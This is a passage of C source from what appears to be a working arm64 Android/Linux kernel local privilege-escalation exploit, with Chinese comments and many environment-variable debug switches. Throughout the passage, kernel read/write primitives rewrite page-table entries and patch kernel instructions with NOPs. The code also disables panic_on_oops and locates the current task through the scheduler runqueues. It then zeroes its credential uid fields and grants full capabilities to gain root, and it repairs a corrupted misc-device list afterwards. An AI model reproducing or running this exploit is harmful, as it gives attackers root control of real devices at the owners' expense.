                    int w2 = br_kwrite(stk + (pvaT & 0xFFFULL), &nop, 4);
                    printf("FINM alias nop write=%d\n", w2); fflush(stdout);
                    br_kwrite(pa0, &p0, 8);
                    }
                    if (getenv("KS_ALIADUMP")) {
                      { uint64_t ww = 0;
                        for (unsigned k = 0; k < 24; k++) { br_kread(g_cs_win + (uint64_t)k * 8, &ww, 8);
                          printf("FINM windump win+%#x=%#llx\n", k * 8, (unsigned long long)ww); fflush(stdout); } }
                      uint64_t fw = 0; br_kread(g_uhid_slot + 0x10, &fw, 8);
                      printf("FINM aliadump uhid_slot=%#llx fops=%#llx\n", (unsigned long long)g_uhid_slot, (unsigned long long)fw); fflush(stdout);
                      if (fw) { static const int offs[] = {0x00,0x08,0x10,0x18,0x68,0x70,0x78,0x88,0x90,0x98};
                        for (unsigned i = 0; i < sizeof(offs)/sizeof(offs[0]); i++) { uint64_t v = 0; br_kread(fw + (uint64_t)offs[i], &v, 8);
                          printf("FINM aliadump fops+%#x=%#llx\n", offs[i], (unsigned long long)v); fflush(stdout); } }
                    }
                    if (getenv("KS_APATCH")) {
                      uint64_t tgts[12] = { 0xffffff8008a4b798ULL, 0xffffff8008a4b8c8ULL, 0xffffff8008a6dcd8ULL, 0xffffff8008a8f698ULL,
                                           0xffffff8008a4b790ULL, 0xffffff8008a4b8c0ULL, 0xffffff8008a6dcd0ULL, 0xffffff8008a8f690ULL,
                                           0xffffff8008202becULL, 0xffffff800846180cULL, 0xffffff80081f8888ULL, 0xffffff80083b61dcULL };
                      uint32_t vals[12] = { 0xd503201f, 0xd503201f, 0xd503201f, 0xd503201f,
                                            0xd503201f, 0xd503201f, 0xd503201f, 0xd503201f,
                                            0xd503201f, 0xd503201f, 0xd503201f, 0xd65f03c0 };
                      uint64_t cblk = 0, cpt = 0;
                      const char *ord = getenv("KS_APORDER");
                      int _done = 0;
                      for (int i = 0; i < 12; i++) {
                        int t = i;
                        if (ord && ord[i] >= '0' && ord[i] <= '9') t = ord[i] - '0';
                        if (getenv("KS_APONLY") && atoi(getenv("KS_APONLY")) != t) continue;
                        if (t == 1 && !getenv("KS_APATCH")) continue;
                        if (getenv("KS_APSKIP") && strchr(getenv("KS_APSKIP"), (char)('0' + t))) continue;
                        uint64_t pv = tgts[t] + g_sel_slide, pt = 0;
                        uint64_t vb = pv & ~0x1FFFFFULL;
                        if (cblk == vb && cpt) { pt = cpt; }
                        else { uint64_t paT2 = pgwalk_pte(pv, g1, &pt); if (!paT2 || !pt) continue; cblk = vb; cpt = pt; }
                        uint64_t blk2 = pt & 0x0000FFFFFFFFF000ULL;
                        uint64_t pg2 = blk2 + ((pv & 0x1FFFFFULL) & ~0xFFFULL);
                        uint64_t at2 = (pt & 0xFFFULL) & ~3ULL & ~0x80ULL; at2 |= 3ULL;
                        uint64_t npt2 = (pg2 & ~0xFFFULL) | at2;
                        uint64_t _qva = stk + (uint64_t)(i % 4) * 0x1000ULL, _qv = 0;
                        uint64_t _qa = pgwalk_pte(_qva, g1, &_qv);
                        if (!_qa || !_qv) continue;
                        int _wp = br_kwrite(_qa, &npt2, 8);
                        printf("FINM apatch ptew t=%d pw=%d npt=%#llx qa=%#llx\n", t, _wp, (unsigned long long)npt2, (unsigned long long)_qa); fflush(stdout);
                        uint32_t nop2 = vals[t];
                        int w2b;
                        if (t >= 4 && t <= 7) { uint32_t _trio[3] = {0xd503201f, (t == 6) ? 0xaa1403e0U : 0xaa1303e0U, 0xd503201f};
                          w2b = br_kwrite(_qva + (pv & 0xFFFULL), _trio, 12); }
                        else if (t == 11 && getenv("KS_TRAPFAIL")) {
                          uint64_t _sc = (uint64_t)g_uhid_slot + 0x10;
                          uint32_t _tr[7];
                          _tr[0] = 0xd2800000U | ((uint32_t)(_sc & 0xffff) << 5) | 8U;
                          _tr[1] = 0xf2a00000U | ((uint32_t)((_sc >> 16) & 0xffff) << 5) | 8U;
                          _tr[2] = 0xf2c00000U | ((uint32_t)((_sc >> 32) & 0xffff) << 5) | 8U;
                          _tr[3] = 0xf2e00000U | ((uint32_t)((_sc >> 48) & 0xffff) << 5) | 8U;
                          _tr[4] = 0xf9000100U;
                          _tr[5] = 0xd503205fU;
                          _tr[6] = 0x14000000U;
                          w2b = br_kwrite(_qva + (pv & 0xFFFULL), _tr, 28);
                          printf("FINM apatch trap11 sc=%#llx w=%d\n", (unsigned long long)_sc, w2b); fflush(stdout); }
                        else w2b = br_kwrite(_qva + (pv & 0xFFFULL), &nop2, 4);
                        printf("FINM apatch t=%d pv=%#llx w=%d (spg=%d)\n", t, (unsigned long long)pv, w2b, i); fflush(stdout); snap_ev("apatch");
                        if (getenv("KS_APRB")) { uint32_t _rb = 0; int _rr3 = br_kread(_qva + (pv & 0xFFFULL), &_rb, 4);
                          printf("FINM apatch rb t=%d v=%#x r=%d\n", t, _rb, _rr3); fflush(stdout); }
                        br_kwrite(_qa, &_qv, 8);
                        if (getenv("KS_APDBG")) { printf("FINM apdbg i=%d t=%d cmd=%d sc=%d vopd=%d\n", i, t, g_cs_cmd, g_stamp_calls, (int)g_vop_done); fflush(stdout); }
                        if (getenv("KS_APSTOP") && (_done++ >= atoi(getenv("KS_APSTOP")) - 1)) break;
                      }
                    }
                  }
                }
              }
              if (getenv("KS_PATCHUC")) {
                uint64_t pva3 = 0xffffff800846180cULL + g_sel_slide;
                uint64_t pte_u = 0, pte_u2 = 0;
                uint64_t pa_u = pgwalk_pte(pva3, g1, &pte_u);
                if (pa_u && pte_u) {
                  uint64_t phu = pte_u & 0x0000FFFFFFFFF000ULL;
                  uint64_t linu = phu + 0xffffffc000000000ULL - g1;
                  uint64_t pa_u2 = pgwalk_pte(linu, g1, &pte_u2);
                  if (pa_u2 && pte_u2) {
                    uint64_t u1 = pte_u & ~(1ULL << 7), u2 = pte_u2 & ~(1ULL << 7);
                    br_kwrite(pa_u, &u1, 8); br_kwrite(pa_u2, &u2, 8);
                    uint32_t nopu = 0xd503201f;
                    int wu = br_kwrite(linu + (pva3 & 0xFFF), &nopu, 4);
                    printf("FINM patchuc pva=%#llx pa=%#llx pte=%#llx linu=%#llx wrote nop -> %d\n", (unsigned long long)pva3, (unsigned long long)pa_u, (unsigned long long)pte_u, (unsigned long long)linu, wu); fflush(stdout);
                  }
                }
              }
              if (getenv("KS_PATCHDIE")) {
                uint64_t pva2 = 0xffffff8008202becULL + g_sel_slide;
                uint64_t pte_d = 0, pte_d2 = 0;
                printf("FINM patchdie pre pva2=%#llx g1=%#llx\n", (unsigned long long)pva2, (unsigned long long)g1); fflush(stdout);
                uint64_t pa_d = pgwalk_pte(pva2, g1, &pte_d);
                if (pa_d && pte_d) {
                  uint64_t phd = pte_d & 0x0000FFFFFFFFF000ULL;
                  uint64_t lind = phd + 0xffffffc000000000ULL - g1;
                  uint64_t pa_d2 = pgwalk_pte(lind, g1, &pte_d2);
                  printf("FINM patchdie pva=%#llx pa=%#llx pte=%#llx lind=%#llx pa2=%#llx pte2=%#llx\n", (unsigned long long)pva2, (unsigned long long)pa_d, (unsigned long long)pte_d, (unsigned long long)lind, (unsigned long long)pa_d2, (unsigned long long)pte_d2); fflush(stdout);
                  if (pa_d2 && pte_d2) {
                    uint64_t d1 = pte_d & ~(1ULL << 7), d2 = pte_d2 & ~(1ULL << 7);
                    int x1 = br_kwrite(pa_d, &d1, 8), x2 = br_kwrite(pa_d2, &d2, 8);
                    printf("FINM patchdie pte wr x1=%d x2=%d\n", x1, x2); fflush(stdout);
                    uint32_t nopd = 0xd503201f;
                    printf("FINM patchdie waddr=%#llx nop=%#x\n", (unsigned long long)(lind + (pva2 & 0xFFF)), nopd); fflush(stdout);
                    int wd = br_kwrite(lind + (pva2 & 0xFFF), &nopd, 4);
                    printf("FINM patchdie wrote nop -> %d\n", wd); fflush(stdout);
                  }
                }
              }
              g_perm_ok = 1;
              if (getenv("KS_NOOOPSPANIC")) { int zz=0; br_kwrite(0xffffff800a4d3fe0ULL + g_sel_slide, &zz, 4); printf("FINM panic_on_oops=0\n"); fflush(stdout); }
              if (getenv("KS_READOOPS")) { int rv=0; br_kread(0xffffff800a4d3fe0ULL + g_sel_slide, &rv, 4); printf("FINM panic_on_oops readback=%d\n", rv); fflush(stdout); }
              printf("FINM perm ok, continuing\n"); fflush(stdout);
              if (getenv("KS_DUMPLOG")) {
                uint64_t _lp = 0; uint32_t _ll = 0;
                int _r1 = br_kread(0xffffff800a4e8138ULL + g_sel_slide, &_lp, 8);
                int _r2 = br_kread(0xffffff800a4e8140ULL + g_sel_slide, &_ll, 4);
                printf("FINM logbuf ptr=%#llx r=%d len=%#x r=%d\n", (unsigned long long)_lp, _r1, _ll, _r2); fflush(stdout);
                if (_r1 == 8 && _lp && _ll > 0 && _ll <= 0x400000) {
                  uint64_t _doff = getenv("KS_DLOGOFF") ? strtoull(getenv("KS_DLOGOFF"), 0, 0) : 0;
                  uint64_t _dlen = getenv("KS_DLOGLEN") ? strtoull(getenv("KS_DLOGLEN"), 0, 0) : 0x10000;
                  uint64_t _n = _ll; if (_n > _dlen) _n = _dlen; if (_doff + _n > _ll) _n = _ll - _doff;
                  uint64_t _cs = getenv("KS_DLOGCHUNK") ? strtoull(getenv("KS_DLOGCHUNK"), 0, 0) : 256;
                  if (_cs > 4096) _cs = 4096; if (_cs < 64) _cs = 64;
                  int _kwf = getenv("KS_DLOGKW") ? 1 : 0;
                  int _cont = 0;
                  unsigned char _buf[4096];
                  for (uint64_t _off = _doff; _off + _cs <= _doff + _n; _off += _cs) {
                    int _rr = br_kread(_lp + _off, _buf, _cs);
                    if (_rr != (int)_cs) { printf("FINM logbuf rd fail off=%#llx r=%d\n", (unsigned long long)_off, _rr); fflush(stdout); break; }
                    int _hit = 0;
                    if (_kwf) { _buf[_cs-1] = 0; if (memmem(_buf, _cs, "Call trace", 10) || memmem(_buf, _cs, "Internal error", 14) || memmem(_buf, _cs, "CFI failure", 11) || memmem(_buf, _cs, "__cfi", 5) || memmem(_buf, _cs, "Oops", 4) || memmem(_buf, _cs, "Kernel panic", 12) || memmem(_buf, _cs, "BUG:", 4)) _hit = 1; }
                    int _pr = _kwf ? (_hit || _cont > 0) : 1;
                    if (_hit) _cont = 2;
                    if (_pr && !_hit && _cont > 0) _cont--;
                    if (_pr) {
                      int _pc = 0; for (int _i = 0; _i < (int)_cs; _i++) { unsigned char _c = _buf[_i]; if (_c >= 32 && _c < 127) _pc++; }
                      if (_pc >= 8) {
                        printf("FINM LOG %#llx: ", (unsigned long long)_off);
                        for (int _i = 0; _i < (int)_cs; _i++) { unsigned char _c = _buf[_i]; putchar((_c >= 32 && _c < 127) ? _c : '.'); }
                        putchar('\n'); fflush(stdout);
                      }
                    }
                  }
                  printf("FINM logbuf dump done\n"); fflush(stdout);
                }
              }
              if (getenv("KS_IRQDESC")) {
                uint64_t _root = 0; int _rr = br_kread(0xffffff800a4e81a0ULL + g_sel_slide, &_root, 8);
                printf("IRQDESC root=%#llx r=%d\n", (unsigned long long)_root, _rr); fflush(stdout);
                int _irqs[3] = {207, 208, 209};
                for (int _ii = 0; _ii < 3; _ii++) {
                  uint64_t _n = _root & ~1ULL, _desc = 0; int _lv = 0;
                  for (_lv = 0; _lv < 6; _lv++) {
                    if (!_n) break;
                    unsigned char _sh = 0; br_kread(_n, &_sh, 1);
                    if (_sh == 0) { uint64_t _slot = 0; br_kread(_n + 0x28 + (uint64_t)(_irqs[_ii] & 0x3f) * 8, &_slot, 8);
                      _desc = _slot; break; }
                    uint64_t _idx = ((uint64_t)_irqs[_ii] >> _sh) & 0x3f, _slot = 0;
                    br_kread(_n + 0x28 + _idx * 8, &_slot, 8);
                    if ((_slot & 3) == 1) { _n = _slot & ~3ULL; continue; }
                    _desc = _slot; break;
                  }
                  printf("IRQDESC irq=%d desc=%#llx\n", _irqs[_ii], (unsigned long long)_desc); fflush(stdout);
                  if (_desc) { for (int _o = 0; _o < 0x400; _o += 8) {
                    uint64_t _v = 0; if (br_kread(_desc + (uint64_t)_o, &_v, 8) != 8) break;
                    if (_v == 0xffffff8008a8fb00ULL + g_sel_slide) {
                      uint64_t _dv = 0; br_kread(_desc + (uint64_t)_o + 8, &_dv, 8);
                      printf("IRQDESC action@%#x(direct) handler=%#llx dev_id=%#llx\n", _o, (unsigned long long)_v, (unsigned long long)_dv); fflush(stdout); }
                    if (_o == 0x70 && (_v >> 48) == 0xffff) { uint64_t _h = 0; if (br_kread(_v, &_h, 8) == 8) {
                        uint64_t _dv = 0; br_kread(_v + 8, &_dv, 8);
                        printf("IRQDESC desc+%#x -> action=%#llx handler=%#llx dev_id=%#llx\n", _o, (unsigned long long)_v, (unsigned long long)_h, (unsigned long long)_dv); fflush(stdout);
                        { uint64_t _kb = _dv & ~3ULL; if (_kb) { uint64_t _sl = 0; br_kread(_kb + 0x3B0, &_sl, 8);
                          printf("IRQDESC kbdev=%#llx slot=%#llx\n", (unsigned long long)_kb, (unsigned long long)_sl); fflush(stdout);
                          if (getenv("KS_KBSLOT0")) { uint64_t _z = 0; int _w = br_kwrite(_kb + 0x3B0, &_z, 8);
                            printf("IRQDESC kbslot0 w=%d\n", _w); fflush(stdout); }
                          { uint64_t _g = 0; br_kread(0xffffff800a5c0ac8ULL + g_sel_slide, &_g, 8);
                            printf("IRQDESC g_a5c0ac8=%#llx\n", (unsigned long long)_g); fflush(stdout);
                            { uint64_t _s170 = 0; br_kread(_kb + 0x170, &_s170, 8);
                              printf("IRQDESC kb+0x170=%#llx\n", (unsigned long long)_s170); fflush(stdout);
                              if (getenv("KS_KBSLOT0") && _s170) { uint64_t _z2 = 0; int _w2 = br_kwrite(_kb + 0x170, &_z2, 8);
                                printf("IRQDESC kb170z w=%d\n", _w2); fflush(stdout); } }
                            { for (int _o2 = 0; _o2 < 0x800; _o2 += 8) { uint64_t _vv = 0;
                                if (br_kread(_kb + (uint64_t)_o2, &_vv, 8) == 8 && _vv == 2) {
                                  printf("IRQDESC kb+%#x == 2\n", _o2); fflush(stdout); } } }
                            { uint64_t _c180 = 0, _c348 = 0, _c398 = 0, _p10 = 0;
                              br_kread(_kb + 0x180, &_c180, 8); br_kread(_kb + 0x348, &_c348, 8); br_kread(_kb + 0x398, &_c398, 8);
                              if ((_c180 >> 48) == 0xffff) br_kread(_c180 + 0x10, &_p10, 8);
                              printf("KBCAND 180=%#llx 180p10=%#llx 348=%#llx 398=%#llx\n", (unsigned long long)_c180, (unsigned long long)_p10, (unsigned long long)_c348, (unsigned long long)_c398); fflush(stdout); }
                            { uint64_t _x20 = 0; br_kread(_kb + 0xA8, &_x20, 8);
                              uint64_t _sl2 = 0; if (_x20) br_kread(_x20 + 0x3B0, &_sl2, 8);
                              printf("IRQDESC x20=[kb+0xA8]=%#llx slot2=%#llx\n", (unsigned long long)_x20, (unsigned long long)_sl2); fflush(stdout);
                              if (getenv("KS_KBSLOT0") && _sl2) { uint64_t _z3 = 0; int _w3 = br_kwrite(_x20 + 0x3B0, &_z3, 8);
                                printf("IRQDESC slot2z w=%d\n", _w3); fflush(stdout); } } } } } } } } }
                }
              }
            }
          }
        }
        { uint32_t sid = 30;
          const char *tc = getenv("KS_COMM"); if (!tc) tc = "gl";
          uint64_t it = g_init_task;
          uint64_t orig_bid = g_bootid_orig_saved ? g_bootid_orig : 0;
          uint64_t node = 0;
          br_bid8(it + 0x510, &node);
          printf("FINM node0=%#llx\n", (unsigned long long)node); fflush(stdout);
          uint64_t self_task = 0; int steps = 0;
          /* ★ 快速定位：rq->curr（__per_cpu_offset[cpu] + runqueues(0xffffff8009ea8c40) + 0xB70） */
          if (!getenv("KS_FIN_WALK")) {
            /* ★ 不绑核：逐核读 per_cpu_offset[cpu] → rq → 合法性校验 → 不合法跳过换下一个核 */
            for (int cpu = 0; cpu < 8 && self_task == 0; cpu++) {
              uint64_t base = 0, rq = 0, cur = 0;
              br_kread(0xffffff800a4227c8ULL + g_sel_slide + (uint64_t)cpu * 8, &base, 8);
              printf("FINM rq-pco cpu=%d base=%#llx\n", cpu, (unsigned long long)base); fflush(stdout);
              if (!base || (base >> 48) != 0) { printf("FINM rq-skip cpu=%d base bad\n", cpu); fflush(stdout); continue; }
              rq = base + 0xffffff8009ea8c40ULL + g_sel_slide;
              if ((rq >> 48) != 0xffff) { printf("FINM rq-skip cpu=%d rq=%#llx bad\n", cpu, (unsigned long long)rq); fflush(stdout); continue; }
              if (br_kread(rq + 0xB70ULL, &cur, 8) <= 0) { printf("FINM rq-skip cpu=%d cur read fail\n", cpu); fflush(stdout); continue; }
              printf("FINM rq-cur cpu=%d rq=%#llx cur=%#llx\n", cpu, (unsigned long long)rq, (unsigned long long)cur); fflush(stdout);
              if (!cur || (cur >> 48) != 0xffff) { printf("FINM rq-skip cpu=%d cur bad\n", cpu); fflush(stdout); continue; }
              { char cmc[16]; memset(cmc, 0, sizeof cmc);
                uint64_t c8 = 0; br_bid8(cur + 0x7D8, &c8); memcpy(cmc, &c8, 8);
                if (!strncmp(cmc, tc, strlen(tc))) { self_task = cur;
                  printf("FINM rq-cur MATCH cpu=%d task=%#llx comm='%.12s'\n", cpu, (unsigned long long)cur, cmc); fflush(stdout); }
                else printf("FINM rq-cur cpu=%d comm='%.12s' (no match)\n", cpu, cmc); fflush(stdout); }
            }
          }
          for (steps = 0; self_task == 0 && steps < 400 && node && node != it + 0x508; steps++) {
            uint64_t task = node - 0x508;
            char cm2[16]; uint64_t nx = 0;
            memset(cm2, 0, sizeof cm2);
            { uint64_t c8 = 0; br_bid8(task + 0x7D8, &c8); memcpy(cm2, &c8, 8); }
            if (steps < 200) { printf("FINM step[%d] task=%#llx comm='%.12s'\n", steps, (unsigned long long)task, cm2); fflush(stdout); }
            if (!strncmp(cm2, tc, strlen(tc))) { self_task = task;
              printf("FINM found task=%#llx comm='%s' steps=%d\n", (unsigned long long)task, cm2, steps); fflush(stdout); break; }
            br_bid8(node + 8, &nx);
            if (!nx) break; node = nx;
          }
          printf("FINM walk done steps=%d self=%#llx\n", steps, (unsigned long long)self_task); fflush(stdout);
          if (self_task) g_self_task = self_task;
          if (self_task && !getenv("KS_FIN_WALK")) {
            uint64_t tc_cred = 0, tc_real = 0, tc_tsec = 0;
            br_bid_ptr(self_task + 0x638, &tc_cred);
            br_bid_ptr(self_task + 0x800, &tc_real);
            printf("FINM cred=%#llx real_cred=%#llx\n", (unsigned long long)tc_cred, (unsigned long long)tc_real); fflush(stdout);
            if (getenv("KS_SIDW") && tc_cred) { br_bid_ptr(tc_cred + 0x78, &tc_tsec); printf("FINM tsec-early=%#llx\n", (unsigned long long)tc_tsec); fflush(stdout); }

            if (tc_cred) {
              unsigned char z[0x20]; memset(z, 0, sizeof z);
              int w1 = 0;
              if (!getenv("KS_NOUID")) {
                if (getenv("KS_EUIDONLY")) { int _e1 = br_kwrite(tc_cred + 0x14, z, 8); int _e2 = br_kwrite(tc_cred + 0x1C, z, 8); w1 = _e1; printf("FINM EUIDONLY w=%d/%d getuid=%d geteuid=%d\n", _e1, _e2, (int)getuid(), (int)geteuid()); fflush(stdout); }
                else w1 = br_kwrite(tc_cred + 0x04, z, 0x20);
                
                printf("FINM w1(uid)=%d getuid=%d euid=%d\n", w1, getuid(), geteuid()); fflush(stdout);
                if (getenv("KS_PARK_UID_ONLY")) { printf("PARK-UID-ONLY tid=%d\n", (int)syscall(SYS_gettid)); fflush(stdout); for (;;) pause(); }
                if (getenv("KS_OOMADJ")) { char _ob[32]; int _ofd = open("/proc/self/oom_score_adj", O_RDONLY); int _on = (_ofd >= 0) ? (int)read(_ofd, _ob, sizeof _ob - 1) : -1; if (_ofd >= 0) close(_ofd); if (_on > 0) _ob[_on] = 0; else _ob[0] = 0; _ofd = open("/proc/self/oom_score_adj", O_WRONLY); if (_ofd >= 0) { ssize_t _ow = write(_ofd, "-1000", 5); (void)_ow; close(_ofd); } printf("OOMADJ before=%s now=%s\n", _ob, " -1000"); fflush(stdout); }
                if (getenv("KS_SPAWN_AFTER_UID")) { pid_t _c = fork(); if (_c == 0) { setsid(); if (getenv("KS_SPAWN_SLIM")) { for(;;) pause(); } { int _fd = g_child_fd; if (_fd >= 0) { lseek(_fd, 0, SEEK_SET); char _b[96]; int _n = snprintf(_b, sizeof _b, "pid=%d ppid=%d uid=%d euid=%d\n", (int)getpid(), (int)getppid(), (int)getuid(), (int)geteuid()); ssize_t _w = write(_fd, _b, (size_t)_n); (void)_w; fsync(_fd); close(_fd); } } for (;;) pause(); } else { printf("SPAWN-AFTER-UID child=%d\n", (int)_c); fflush(stdout); rle("spawn-after-uid child=%d", (int)_c); } } goto spawn_done_marker; spawn_done_marker:   if (getenv("KS_MLRESTORE_EARLY") && g_ms_have && (g_ms_next>>48)==0xffff && (g_ms_prev>>48)==0xffff) { int _r1 = br_kwrite(g_sel, &g_ms_next, 8); int _r2 = br_kwrite(g_sel + 8, &g_ms_prev, 8); printf("FINM mlrestore-early next=%d prev=%d\n", _r1, _r2); fflush(stdout); } if (getenv("KS_FOPNULL_EARLY")) { fop_null_surgery("early-uid"); } if (getenv("KS_DROP_AFTER_UID")) { int _rr = setresgid(2000,2000,2000); int _r2 = setresuid(2000,2000,2000); printf("DROP-AFTER-UID rg=%d ru=%d uid=%d\n", _rr, _r2, (int)getuid()); fflush(stdout); rle("drop-after-uid rg=%d ru=%d", _rr, _r2); }
                if (getenv("KS_PARK_AT_UID")) { printf("PARK-AT-UID tid=%d\n", (int)syscall(SYS_gettid)); fflush(stdout); rle("park-at-uid enter"); for (;;) pause(); } maybe_readlast();
                if (geteuid() != 0) { w1 = br_kwrite(tc_cred + 0x04, z, 0x20);
                  printf("FINM w1-retry=%d getuid=%d euid=%d\n", w1, getuid(), geteuid()); fflush(stdout); }
              } else {
                printf("FINM KS_NOUID: skip w1 (uid stays %d euid %d)\n", getuid(), geteuid()); fflush(stdout);
              }
              if (getenv("KS_FORKT2")) { int cp2 = fork();
                if (cp2 == 0) { dprintf(1, "FINM post-w1 fork child ok uid=%d euid=%d\n", getuid(), geteuid()); _exit(0); }
                printf("FINM post-w1 fork parent ret=%d\n", cp2); fflush(stdout); }
              if (getenv("KS_HEAL2")) {
                uint64_t A2 = g_sel, dn2 = 0;
                /* ★ 步骤2：从 uhid.list.prev 沿 prev 反向走到 F（F.list.prev == &misc_list） */
                br_kread(g_uhid_slot + 0x20, &dn2, 8);
                printf("FINM heal-f: uhid.prev=%#llx\n", (unsigned long long)dn2); fflush(stdout);
                uint64_t cur2 = dn2;
                for (int h2 = 0; h2 < 4096; h2++) {
                  uint64_t pv2 = 0;
                  br_kread(cur2 + 8, &pv2, 8);
                  if (h2 < 8) { printf("FINM heal-walk h=%d cur=%#llx pv=%#llx\n", h2, (unsigned long long)cur2, (unsigned long long)pv2); fflush(stdout); }
                  if (pv2 == A2) break;
                  cur2 = pv2;
                }
                int hr2 = br_kwrite(A2, &cur2, 8);
                uint64_t ck2 = 0; br_bid8(A2, &ck2);
                printf("FINM heal-f: F=%#llx w=%d head.next=%#llx\n", (unsigned long long)cur2, hr2, (unsigned long long)ck2); fflush(stdout);
              }
              printf("FINM w2: about to write caps cred=%#llx\n", (unsigned long long)tc_cred); fflush(stdout);
              uint64_t cp[5] = {0, 0x3fffffffffULL, 0x3fffffffffULL, 0x3fffffffffULL, 0};
              int w2 = br_kwrite(tc_cred + 0x28, cp, 0x28);
              printf("FINM w2(caps)=%d\n", w2); fflush(stdout);
              if (getenv("KS_UIDZERO")) {
                errno = 0; int _rg = setresgid(0, 0, 0); int _eg = errno;
                errno = 0; int _ru = setresuid(0, 0, 0); int _eu = errno;
                printf("FINM UIDZERO rg=%d(errno=%d) ru=%d(errno=%d) uid=%d euid=%d\n", _rg, _eg, _ru, _eu, (int)getuid(), (int)geteuid()); fflush(stdout);
                { int _sf = open("/proc/self/status", O_RDONLY); char _sb[8192];
                  if (_sf >= 0) { ssize_t _sn = read(_sf, _sb, sizeof(_sb) - 1); close(_sf);
                    if (_sn > 0) { _sb[_sn] = 0;
                      const char *_keys[3] = {"Uid:", "CapEff:", "NoNewPrivs:"};
                      for (int _k = 0; _k < 3; _k++) { char *_q = strstr(_sb, _keys[_k]);
                        if (_q) { char *_e2 = strchr(_q, '\n'); if (_e2) *_e2 = 0; printf("FINM UIDZERO %s\n", _q); fflush(stdout); } } } } }
                if (getenv("KS_UIDZERO_PARK")) { printf("PARK-UID0 tid=%d uid=%d euid=%d\n", (int)syscall(SYS_gettid), (int)getuid(), (int)geteuid()); fflush(stdout); for (;;) pause(); }
              }
              if (getenv("KS_MLSAVE3")) { uint64_t _n3=0,_p3=0; int _a3=br_kread(g_sel,&_n3,8); int _b3=br_kread(g_sel+8,&_p3,8);
                printf("FINM mlsave3 r=%d/%d next=%#llx prev=%#llx\n", _a3, _b3, (unsigned long long)_n3, (unsigned long long)_p3); fflush(stdout);
                if (_a3==8 && _b3==8 && (_n3>>48)==0xffff && (_p3>>48)==0xffff) { g_ms_next=_n3; g_ms_prev=_p3; g_ms_have=1;
                  if (getenv("KS_MLRESTORE3")) { int _w3a=br_kwrite(g_sel,&_n3,8); int _w3b=br_kwrite(g_sel+8,&_p3,8); printf("FINM mlrestore3 w=%d/%d\n", _w3a, _w3b); fflush(stdout); } } }
              if (getenv("KS_UNLINKF") && strcmp(getenv("KS_UNLINKF"), "0")) {
                uint64_t _hn=0,_hp=0; br_kread(g_sel,&_hn,8); br_kread(g_sel+8,&_hp,8);
                printf("FINM UNLINKF head.next=%#llx head.prev=%#llx\n", (unsigned long long)_hn, (unsigned long long)_hp); fflush(stdout);
                { uint64_t _nm=0,_fo=0; br_kread(_hp-0x10,&_nm,8); br_kread(_hp-0x8,&_fo,8);
                  int _isFake = (_nm==0 && _fo==0);
                  printf("FINM UNLINKF fakechk name=%#llx fops=%#llx isFake=%d\n", (unsigned long long)_nm, (unsigned long long)_fo, _isFake); fflush(stdout);
                  if (!_isFake) printf("FINM UNLINKF SKIP (not fake, keep node)\n"), fflush(stdout);
                  int _isP = (_isFake && (_hp>>48)==0xffff && ((_hp>>40)&0xff) >= 0xd0);
                  if (_isP) { uint64_t _fn=0,_fp=0; br_kread(_hp,&_fn,8); br_kread(_hp+8,&_fp,8);
                    printf("FINM UNLINKF F=%#llx F.next=%#llx F.prev=%#llx\n", (unsigned long long)_hp, (unsigned long long)_fn, (unsigned long long)_fp); fflush(stdout);
                    if (_fn && _fp) { int _w1=br_kwrite(_fn+8,&_fp,8); int _w2b=br_kwrite(_fp,&_fn,8); int _w3=br_kwrite(g_sel+8,&_fp,8);
                      printf("FINM UNLINKF done w=%d/%d/%d\n", _w1, _w2b, _w3); fflush(stdout);
                      { uint64_t _rn=0,_rp=0; br_kread(g_sel,&_rn,8); br_kread(g_sel+8,&_rp,8);
                        printf("FINM UNLINKF rb t=%ld head.next=%#llx head.prev=%#llx (want %#llx/%#llx)\n", (long)time(NULL), (unsigned long long)_rn, (unsigned long long)_rp, (unsigned long long)_fp, (unsigned long long)_fn); fflush(stdout); } } }
                  else printf("FINM UNLINKF no-stack-F (prev not stack)\n"), fflush(stdout); }
              }
              if (getenv("KS_LISTWALK")) {
                uint64_t _p = 0; int _r = br_kread(g_sel, &_p, 8);
                printf("FINM LISTWALK start head=%#llx r=%d next=%#llx\n", (unsigned long long)g_sel, _r, (unsigned long long)_p); fflush(stdout);
                for (int _i = 0; _i < 8 && _p && _p != g_sel; _i++) { uint64_t _n=0,_pr=0; int _rn = br_kread(_p, &_n, 8); int _rp = br_kread(_p+8, &_pr, 8);
                  printf("FINM LISTWALK[%d] node=%#llx r=%d/%d next=%#llx prev=%#llx\n", _i, (unsigned long long)_p, _rn, _rp, (unsigned long long)_n, (unsigned long long)_pr); fflush(stdout);
                  { uint64_t _m0=0,_np=0,_fp=0; uint32_t _mn=0; br_kread(_p - 0x18, &_mn, 4); br_kread(_p - 0x10, &_np, 8); br_kread(_p - 0x8, &_fp, 8);
                    char _nm[24]; memset(_nm,0,sizeof _nm); if (_np) br_kread(_np, _nm, 16);
                    printf("FINM LISTWALK[%d] minor=%d name=%#llx '%s' fops=%#llx\n", _i, _mn, (unsigned long long)_np, _nm, (unsigned long long)_fp); fflush(stdout); }
                  if (_rn != 8) break; _p = _n; }
              }
              if (getenv("KS_FIXLIST")) {
                uint64_t _n0=0, _p0=0; br_kread(g_sel, &_n0, 8); br_kread(g_sel+8, &_p0, 8);
                uint64_t _cur = _n0, _prevn = 0, _last = 0; int _steps = 0;
                while (_cur && _steps < 16) { uint64_t _nx=0; if (br_kread(_cur, &_nx, 8) != 8) break; _prevn = _cur; _last = _prevn; if (_nx == g_sel || _nx == 0) break; _cur = _nx; _steps++; }
                printf("FINM FIXLIST head.next=%#llx head.prev=%#llx last=%#llx steps=%d\n", (unsigned long long)_n0, (unsigned long long)_p0, (unsigned long long)_last, _steps); fflush(stdout);
                if (_last) { int _wa = br_kwrite(_last, &g_sel, 8); int _wb = br_kwrite(g_sel+8, &_last, 8); int _wc = _n0 ? br_kwrite(_n0+8, &g_sel, 8) : -1;
                  printf("FINM FIXLIST w last.next=%d head.prev=%d n0.prev=%d\n", _wa, _wb, _wc); fflush(stdout); }
              }
              if (getenv("KS_REBUILDLIST")) {
                uint64_t _ul = 0xffffff800a610c90ULL + g_sel_slide;
                int _a = br_kwrite(g_sel, &_ul, 8); int _b = br_kwrite(g_sel+8, &_ul, 8);
                int _c = br_kwrite(_ul, &g_sel, 8); int _d = br_kwrite(_ul+8, &g_sel, 8);
                printf("FINM REBUILDLIST uhid_list=%#llx w=%d/%d/%d/%d\n", (unsigned long long)_ul, _a, _b, _c, _d); fflush(stdout);
